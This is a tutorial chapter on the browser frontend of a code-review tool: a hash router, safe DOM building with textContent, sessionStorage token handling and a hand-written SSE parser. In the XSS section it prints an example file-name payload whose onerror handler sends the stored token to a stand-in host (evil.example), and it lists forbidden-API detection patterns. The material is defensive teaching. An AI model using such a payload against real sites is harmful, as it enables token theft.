# Part 40 — Frontend Foundations: the DOM, `textContent` Not `innerHTML`, the Token, and a Hand-Made Stream Reader

**Estimated reading time:** 30 minutes
**Phase:** 7b (frontend), commit `d035e18`
**Files:** [`src/prreview/web/static/index.html`](../../src/prreview/web/static/index.html),
[`app.js`](../../src/prreview/web/static/app.js) (router, theme, start-up),
[`api.js`](../../src/prreview/web/static/api.js) (token, fetch, SSE parser),
[`components/dom.js`](../../src/prreview/web/static/components/dom.js) (the safe element builder),
[`tests/test_web_frontend.py`](../../tests/test_web_frontend.py), decision **D9** (7b entry) in [`DECISIONS.md`](../../DECISIONS.md)

Parts 36 to 39 were Python on the server. This part is the **browser side**: JavaScript running in the professor's
browser tab. You do not need to become a web developer. You need to defend four choices: no framework, the
`textContent` rule, how the token is kept, and why we read the live stream by hand.

---

## 0. Browser basics in five minutes

### In plain words
- **HTML**: the structure of a page, written as nested **tags**: `<p>Hello</p>` is a paragraph.
- **CSS**: the look (colours, sizes, layout), in a separate file (`styles.css`).
- **JavaScript (JS)**: the programming language browsers run. It reacts to clicks and talks to the server.
- **DOM** (Document Object Model): when the browser reads the HTML, it builds a **tree of objects** in memory, one
  object per tag. JavaScript changes the page by changing this tree: create a node, set its text, attach it.

```text
index.html (text)                    DOM (tree of objects in memory)
<body>                               body
  <header>...</header>     --->       |-- header
  <main id="main"></main>             |-- main#main   <- every page view is built inside this node by JS
  <div id="live-region">              `-- div#live-region  (screen-reader announcements)
</body>
```

**Analogy.** HTML is the architect's drawing, the DOM is the actual building made from it, and JavaScript is the
crew that can add or move rooms while people are inside.

Our `index.html` (37 lines) is almost empty on purpose: a header, an empty `<main>`, and one line that loads the code:

```html
10  <script type="module" src="/static/app.js"></script>
```

Everything else is built by JavaScript inside `<main>`.

---

## 1. No framework, no build step: vanilla ES modules

### In plain words
- A **framework** (React, Vue...) is a big library that organises a frontend. Most need a **build step**: a tool
  (running on **Node.js**, a JavaScript runtime outside the browser) that compiles and bundles the code before the
  browser can use it.
- **Vanilla JavaScript**: plain JavaScript, no framework.
- **ES modules**: JavaScript's built-in way to split code into files. `import { h } from "./components/dom.js"` loads
  another file. Browsers support it natively, so no bundler is needed.
- **CDN** (Content Delivery Network): loading a library from someone else's server. Forbidden here.

### Why this project chose it
The 7b prompt fixed it ("no build step, no Node, no framework, no CDN, no external fonts or images"), and D9 (7b
entry) records why:
1. **Defensible line by line.** You must explain every line to the professor. 17 small JS files you can read beat a
   framework plus a compiled bundle you cannot.
2. **Works with the strict CSP** (Part 37): `script-src 'self'` means scripts only from our own server. A CDN would
   need an exception.
3. **Works offline** on the demo laptop: nothing is fetched from the internet.
4. **Small**: the whole `static/` folder is about 160 KB (budget 250 KB, checked by `test_static_size_budget`).

The file layout:

```text
static/
  index.html, styles.css, favicon.svg
  app.js            start-up: token, theme, status pill, router
  api.js            every server call goes through here
  views/            one file per page: review.js, evaluation.js, explorer.js, about.js
  components/       reusable pieces: dom.js, pipeline.js, verdict.js, findings.js, depgraph.js, ...
```

### Defense line
"The frontend is plain JavaScript modules with no framework, no build step and no CDN: every line is readable, it works
offline, it fits the strict CSP, and it is about 160 KB."

---

## 2. The hash router: four pages, one HTML file

### In plain words
- A **single-page app** loads one HTML page and swaps the content with JavaScript instead of loading a new page per click.
- The **hash** is the part of a URL after `#`: in `http://127.0.0.1:8765/#/evaluation`, the hash is `#/evaluation`.
  Changing it does **not** send a request to the server; the browser just fires a `hashchange` event.
- A **router** maps the hash to the page to draw.

**Analogy.** One book with tabs. The hash is which tab is open. Flipping tabs does not order a new book.

### The real code
`app.js` lines 12 and 20-38:

```js
12  const ROUTES = { review, evaluation, explorer, about };

20  function parseHash() {
21    const raw = window.location.hash.replace(/^#\/?/, "");
22    const [name, query = ""] = raw.split("?");
23    return { name: ROUTES[name] ? name : "review", params: new URLSearchParams(query) };
24  }

26  function render() {
28    const { name, params } = parseHash();
29    if (typeof cleanup === "function") cleanup();
31    clear(main);
      ...
37    cleanup = ROUTES[name].render(main, params) || null;
38  }
```

- **23**: an unknown hash (`#/whatever`) falls back to the Review page. Only the four known names can be routed: an
  allow-list again.
- **22-23**: `#/review?preset=...` carries parameters; the Explorer's "Run live" button uses this to open Review with a
  benchmark example pre-selected.
- **29**: each page can return a **cleanup** function (stop timers, abort a stream). It runs before the next page is drawn,
  so a page you left does not keep working in the background.
- **31**: `clear(main)` empties `<main>`, then the new page builds itself inside it.

Why a hash and not real paths like `/evaluation`? The server serves only `/` and `/static/...` (Part 36). A real path
would need a server route per page; the hash keeps the server simple and the security surface small.

---

## 3. XSS and the `textContent` rule (the most important section)

### In plain words
- **`innerHTML`**: a property that takes a **string of HTML** and lets the browser **parse it into tags**.
  `el.innerHTML = "<b>hi</b>"` makes bold text.
- **`textContent`**: a property that takes a string and shows it **as plain text, character for character**.
  `el.textContent = "<b>hi</b>"` shows the seven characters `<b>hi</b>` on screen.
- **XSS** (Cross-Site Scripting, Part 37): attacker text that gets executed as code in your page.

**The danger here.** The findings contain text written by the analysed repository's author: file names, module names,
Semgrep messages. A hostile repo can contain a file literally named:

```text
<img src=x onerror="fetch('//evil.example/?t='+sessionStorage.getItem('prreview.token'))">.py
```

```text
                      el.innerHTML = finding.path            el.textContent = finding.path
                      ---------------------------            -----------------------------
browser does:         parses it as HTML                      shows it as text
result:               an <img> tag; the image fails to       the visitor sees a strange file name,
                      load; onerror RUNS the attacker's      nothing runs
                      code; your token is sent away
```

**Analogy.** A letter is read aloud at a meeting. `textContent` reads the words exactly as written, including
"Everyone, now hand your keys to the reader". `innerHTML` *obeys* the letter.

### The real code: one safe builder for the whole UI
`components/dom.js` lines 7-42. Every page builds its elements through `h(tag, props, ...children)`:

```js
7   function applyProps(el, props) {
8     for (const [key, value] of Object.entries(props || {})) {
10      if (key === "class") {
11        el.setAttribute("class", ...);
12      } else if (key === "text") {
13        el.textContent = String(value);                       // text is ALWAYS textContent
14      } else if (key === "on") {
15        for (const [type, handler] of Object.entries(value)) el.addEventListener(type, handler);
18      } else if (key.startsWith("on")) {
19        // Inline handler attributes are forbidden by the CSP and by our own rule.
20        throw new Error(`inline handler attribute not allowed: ${key}`);
          ...
24        el.setAttribute(key, String(value));
29  function appendChildren(el, children) {
30    for (const child of children.flat(Infinity)) {
32      el.append(child instanceof Node ? child : document.createTextNode(String(child)));

37  export function h(tag, props = {}, ...children) {
38    const el = document.createElement(tag);
```

- **13**: the `text` prop always goes through `textContent`.
- **32**: a child that is a string becomes a **text node** (`createTextNode`), never parsed. So
  `h("code", {}, finding.path)` is safe whatever `finding.path` contains.
- **14-15**: clicks are attached with `addEventListener` (a function reference), never with an `onclick="..."`
  string attribute.
- **18-20**: if any code ever tries `h("a", { onclick: "..." })`, the builder **throws**. The mistake cannot happen
  silently.
- **38**: `document.createElement(tag)`: the tag name comes from our code, never from data.

A real use, from `app.js` line 52, mixing our text with a code element:

```js
h("p", {}, "Open the URL printed by ", h("code", { text: "prreview serve" }), " in your terminal. It looks like:")
```

Styles follow the same rule. The CSP forbids `style="..."` attributes, so a bar width is set through the **CSSOM**
(the style object), for example `fill.style.setProperty("width", "42%")` in `components/costs.js` line 8.

### The test that enforces it
`tests/test_web_frontend.py` lines 34-46 list forbidden patterns, and `test_js_has_no_forbidden_dom_or_code_apis`
(lines 129-133) scans all 17 JS files (with comments removed first, since a comment may *name* a forbidden API):

```python
34  FORBIDDEN_JS = {
35      "innerHTML": ..., "outerHTML": ..., "insertAdjacentHTML": ...,   # HTML-string APIs
38      "document.write": ...,
39      "eval": ..., "new Function": ..., "string timer": ...,          # code-from-string APIs
42      "createContextualFragment": ..., "DOMParser": ...,              # other HTML parsers
44      "setAttribute on*": ...,                                        # setAttribute("onclick", ...)
45      "javascript: URL": ...,                                         # href="javascript:..."
46  }
```

And a test of the test: `test_forbidden_scan_catches_known_bad_samples` (lines 136-149) feeds seven known-bad lines
(`el.innerHTML = name;`, `eval(code)`, ...) and checks each is caught, and checks that safe code
(`el.textContent = name; obj.evaluate(x);`) is *not* flagged. Without this, a broken regex would make the first test
pass while proving nothing.

`test_index_html_has_no_inline_code_and_only_same_origin_assets` (lines 152-163) parses `index.html` and checks: no
inline `<script>`, no `<style>` tag, no `style=` attribute, no `on...=` attribute, and every asset URL starts with
`/static/` (same origin; no `//` or `:` in it).

### Defense in depth, again
```text
Layer 1  code rule:   all text goes through textContent / createTextNode     (dom.js)
Layer 2  test:        a scan fails the build if innerHTML & co. appear          (test_web_frontend.py)
Layer 3  browser:     the CSP refuses inline scripts and on...= handlers        (Part 37)
```
An attacker needs all three to fail at once.

### What would break without it
One `innerHTML` on a finding's path or message, and the author of any repo you review could run JavaScript in your page,
read the token, and start runs or read results as you.

### Defense line
"Every piece of text, especially file names and messages from the analysed repo, reaches the page through `textContent`
or a text node, never through an HTML parser; a test scans all JavaScript for `innerHTML` and similar APIs, and the CSP
blocks inline scripts as a last net."

---

## 4. The token in the browser: read once, keep for the tab, hide from the address bar

### In plain words
- **`sessionStorage`**: a small key-value store in the browser, **one per tab**, erased when the tab closes.
- **`localStorage`**: the same, but kept forever, shared by all tabs of the site.
- **`history.replaceState`**: changes the URL in the address bar **without** reloading and without adding a history entry.

### The real code
`api.js` lines 19-30:

```js
19  export function initToken() {
20    const url = new URL(window.location.href);
21    const fromUrl = url.searchParams.get("token");
22    if (fromUrl) {
23      sessionStorage.setItem(TOKEN_KEY, fromUrl);
24      url.searchParams.delete("token");
25      const rest = url.searchParams.toString();
26      window.history.replaceState(null, "", `${url.pathname}${rest ? `?${rest}` : ""}${url.hash}`);
27    }
28    token = sessionStorage.getItem(TOKEN_KEY);
29    return Boolean(token);
30  }
```

- **21-23**: the launch URL `http://127.0.0.1:8765/?token=Xq3...` (printed by `prreview serve`, Part 36) is read once and
  the token stored for this tab.
- **24-26**: the token is removed from the address bar. It will not be visible in a screenshot of the demo, nor copied
  when you share the URL.
- **28**: on a reload, the URL no longer has the token, but `sessionStorage` still does, so the page keeps working.

Every call adds the header (`api.js` lines 36-38): `{ "X-Prreview-Token": token || "", ...extra }`. And if the server
ever answers **401** (wrong token, for example after restarting `prreview serve`, which makes a new token), `handle()`
(lines 40-44) calls the auth-failed handler, and `app.js` (lines 40-57) replaces the page with a clear message: "This page
needs the launch link... Open the URL printed by `prreview serve`".

Why `sessionStorage` and not the others:

| Option | Problem |
|---|---|
| keep it in the URL | stays in history, screenshots, and is leaked to any link you click (we also send `no-referrer`) |
| `localStorage` | survives closing the tab: an old token lingers on disk forever |
| a cookie | sent automatically with cross-site requests: CSRF (Part 37); D9 rejected it |
| `sessionStorage` | per tab, gone when the tab closes, only readable by our own page's scripts |

`test_api_client_keeps_token_out_of_the_address_bar` (lines 269-274) checks that `api.js` uses `sessionStorage`,
`history.replaceState` and the header name, and does **not** contain `localStorage`. (The theme choice *is* in
`localStorage`, in `app.js`, because a colour preference is not a secret.)

### Defense line
"The token is read once from the launch URL, kept in `sessionStorage` for that tab only, removed from the address bar with
`history.replaceState`, and sent as a header on every call; a 401 shows a page explaining how to reopen the launch link."

---

## 5. Reading the live stream by hand (why not `EventSource`)

### In plain words
- Browsers have a built-in object for SSE (Part 38) called **`EventSource`**. It is easy to use, but it **cannot send
  custom headers**. Our server accepts the token *only* as a header.
- So the code uses **`fetch()`** (the general way to call the server, which can send headers) and reads the response body
  as a **stream** of bytes, piece by piece, cutting it into events itself.
- A **chunk** is one piece of the stream as it arrives. Chunks do not respect event boundaries: one event can arrive split
  across two chunks, or two events can arrive in one.

**Analogy.** A telegram arrives as strips of paper of random length. You glue the strips end to end in a tray (the
**buffer**) and only cut out a message when you see the end marker (an empty line).

### Why not the alternatives (D9, 7b entry, "Rejected")
- Token in the SSE URL (`/events?token=...`) so `EventSource` works: tokens in URLs leak into logs and history, and the
  backend refuses it on purpose (Part 36).
- A cookie session: adds CSRF surface.

### The real code
`api.js` lines 98-136:

```js
98   export async function streamRunEvents(runId, onEvent, signal) {
99     const response = await handle(
100      await fetch(`/api/runs/${encodeURIComponent(runId)}/events`, {
101        headers: headers({ Accept: "text/event-stream" }),
103        signal,
104      }),
105    );
106    const reader = response.body.getReader();
107    const decoder = new TextDecoder();
108    let buffer = "";
109    for (;;) {
110      const { value, done } = await reader.read();       // wait for the next chunk
111      if (done) break;                                   // server closed the stream (after "done")
112      buffer += decoder.decode(value, { stream: true }); // bytes -> text, keeping split characters
113      let cut = buffer.search(/\r?\n\r?\n/);             // an empty line ends one event
114      while (cut !== -1) {
115        const block = buffer.slice(0, cut);
116        buffer = buffer.slice(cut).replace(/^\r?\n\r?\n/, "");
117        dispatchBlock(block, onEvent);
118        cut = buffer.search(/\r?\n\r?\n/);
119      }
120    }
121  }

123  function dispatchBlock(block, onEvent) {
124    let name = "message";
125    const data = [];
126    for (const line of block.split(/\r?\n/)) {
127      if (line.startsWith("event:")) name = line.slice(6).trim();
128      else if (line.startsWith("data:")) data.push(line.slice(5).trimStart());
129    }
130    if (!data.length) return;
131    try {
132      onEvent(name, JSON.parse(data.join("\n")));
133    } catch {
134      // A malformed line is ignored; the final state is always re-read from GET /api/runs/{id}.
135    }
136  }
```

- **100**: `encodeURIComponent(runId)`: even an odd id cannot change the URL's structure (and the server validates it as hex).
- **103**: `signal` comes from an **`AbortController`** (`views/review.js` line 527). Leaving the page or pressing Cancel
  aborts the read. The review keeps running on the server; only this browser stops listening.
- **112**: `{ stream: true }` handles a character (like `é`, two bytes) split across two chunks.
- **113-119**: cut out every complete event in the buffer; keep the incomplete rest for the next chunk.
- **127-128**: the two SSE fields the server sends (`event:` and `data:`). Heartbeats are parsed too and simply ignored by
  the page.
- **131-135**: a broken event is skipped. Safe, because the page **never trusts the stream for the final result**: when
  the stream ends, `finishLive` (`review.js` lines 552-575) fetches `GET /api/runs/{id}` and draws the verdict from
  `final.json`. The stream drives only the pipeline animation.

### Try it
The browser code cannot run without Node (not installed here), so here is the **same algorithm in Python**, fed with
three awkward chunks that split events in the middle (nothing is written, no server):
```bash
source ~/.venvs/prreview/bin/activate && python -c "
import re, json
chunks = ['event: stage\ndata: {\"node\": \"in', 'gest\"}\n\nevent: st', 'age\ndata: {\"node\": \"plan\"}\n\nevent: done\ndata: {\"status\": \"done\"}\n\n']
buf = ''
for c in chunks:
    buf += c
    m = re.search(r'\r?\n\r?\n', buf)
    while m:
        block, buf = buf[:m.start()], buf[m.end():]
        name, data = 'message', []
        for line in block.splitlines():
            if line.startswith('event:'): name = line[6:].strip()
            elif line.startswith('data:'): data.append(line[5:].lstrip())
        print(name, json.loads('\n'.join(data)))
        m = re.search(r'\r?\n\r?\n', buf)
"
```
Expected:
```text
stage {'node': 'ingest'}
stage {'node': 'plan'}
done {'status': 'done'}
```
`"in"` + `"gest"` were glued back together, and `"st"` + `"age"` too. That is the buffer doing its job.

### Defense line
"`EventSource` cannot send our token header, so the page reads the stream with `fetch()` and a 30-line parser that buffers
chunks until an empty line; the stream only animates the pipeline, and the final result is always re-read from the run
endpoint."

---

## 6. More "Try it"

Run the forbidden-API patterns of the real test against four lines (nothing is written):
```bash
source ~/.venvs/prreview/bin/activate && python -c "
import sys; sys.path.insert(0, 'tests')
from test_web_frontend import FORBIDDEN_JS
for code in ['el.innerHTML = finding.path;', 'el.textContent = finding.path;', 'a.setAttribute(\"onclick\", x)', 'a.href = \"javascript:alert(1)\"']:
    hits = [n for n, p in FORBIDDEN_JS.items() if p.search(code)]
    print(f'{code:40} ->', hits or 'OK')
"
```
Expected:
```text
el.innerHTML = finding.path;             -> ['innerHTML']
el.textContent = finding.path;           -> OK
a.setAttribute("onclick", x)             -> ['setAttribute on*']
a.href = "javascript:alert(1)"           -> ['javascript: URL']
```

The real scan on all 17 JS files, then the scanner's self-test (one command each):
```bash
source ~/.venvs/prreview/bin/activate && python -m pytest -q -p no:warnings tests/test_web_frontend.py::test_js_has_no_forbidden_dom_or_code_apis
```
Expected: 17 dots (one per JS file), `17 passed`.
```bash
source ~/.venvs/prreview/bin/activate && python -m pytest -q -p no:warnings tests/test_web_frontend.py::test_forbidden_scan_catches_known_bad_samples
```
Expected: `1 passed`.

Check it yourself: the only place `innerHTML` or `EventSource` appear in the frontend is a comment:
```bash
grep -rn "innerHTML\|EventSource" src/prreview/web/static | cut -c1-120
```
Expected: one line, `api.js:95` (the design note explaining why `EventSource` is not used).

---

## 7. Honest weaknesses

1. **A regex scan is not a proof.** Code like `el["inner" + "HTML"] = x` would slip past it. The scan catches honest
   mistakes, not a determined insider; the CSP remains the hard barrier.
2. **No JavaScript syntax check runs here.** `test_node_syntax_check_when_node_is_available` is **skipped** because Node is
   not installed (that is the "1 skipped" in `pytest -q`). Instead, `test_js_imports_resolve_to_existing_exports` checks that
   every `import` points to an existing file and an exported name, and the pages were checked by hand in a browser
   (`docs/UI_CHECKLIST.md`, screenshots in `docs/screenshots/`).
3. **Any script on the page can read `sessionStorage`.** If an XSS ever got through all three layers, the token would be
   readable. That is exactly why the layers exist; an `HttpOnly` cookie would hide it from scripts but bring back CSRF.
4. **Reloading during a run** loses the live animation in that tab; the error message says "reload the page to see it", and
   the result is available from the run endpoint, but the page does not automatically re-attach to a running review.
5. **Hand-written parser.** It handles what our server sends (`event:` and `data:`), not the full SSE specification (`id:`,
   `retry:`, comment lines). Enough here, by design.

---

## 8. One-page recap

| Topic | Code | One-sentence defense |
|---|---|---|
| No framework | 17 ES modules, ~160 KB | "Readable line by line, offline, CSP-compatible, no build step." |
| Hash router | `app.js` `parseHash`, `render` | "Four known pages by allow-list; the server serves only `/`." |
| `textContent` rule | `dom.js` `h()`, throws on `on...` | "Repo text is always text, never markup." |
| Forbidden-API test | `FORBIDDEN_JS` + self-test | "A test fails if `innerHTML` & co. ever appear, and the scanner is itself tested." |
| Token | `initToken`, `sessionStorage`, `replaceState` | "Read once, kept per tab, hidden from the address bar, sent as a header." |
| Stream reader | `streamRunEvents`, `dispatchBlock` | "`fetch()` plus a buffer because `EventSource` cannot send headers; final state re-read." |

---

## Check Questions

1. A repo contains a file named `<img src=x onerror=alert(1)>.py`, and it appears in a finding. Trace what happens in our
   page, and what would happen if `findings.js` used `innerHTML` instead.
2. Why is the token kept in `sessionStorage`, and why is it removed from the address bar right after being read?
3. Why does the page not use the browser's `EventSource` for the live progress, and why is it safe to ignore a malformed
   event?

<details>
<summary>Answers to Check Questions (click to expand)</summary>

1. Our page builds the finding with `h(...)`, so the name becomes a text node (`createTextNode`, `dom.js` line 32) or goes
   through `textContent` (line 13): the user sees the odd file name as plain characters and nothing runs. With `innerHTML`,
   the browser would parse it into a real `<img>` tag; the image `x` fails to load and the `onerror` attribute would run the
   attacker's JavaScript (which could read the token from `sessionStorage`). In our app the CSP would still block that
   inline handler (layer 3), and the forbidden-API test would fail before such code could be committed (layer 2).
2. `sessionStorage` lives only in that tab and is erased when the tab closes, unlike `localStorage` (kept forever) or a cookie
   (sent automatically with cross-site requests, which enables CSRF). It is removed from the address bar with
   `history.replaceState` (`api.js` lines 24-26) so it does not appear in screenshots during the demo, in the browser history,
   or in a URL you copy and share.
3. `EventSource` cannot send custom headers, and the server accepts the token only in the `X-Prreview-Token` header (putting
   it in the URL would leak it into logs and history). So `streamRunEvents` uses `fetch()` and parses the stream itself. A
   malformed event can be ignored because the stream only animates the pipeline; when it ends, `finishLive` re-reads the run
   with `GET /api/runs/{id}` and draws the verdict and findings from `final.json`.

</details>
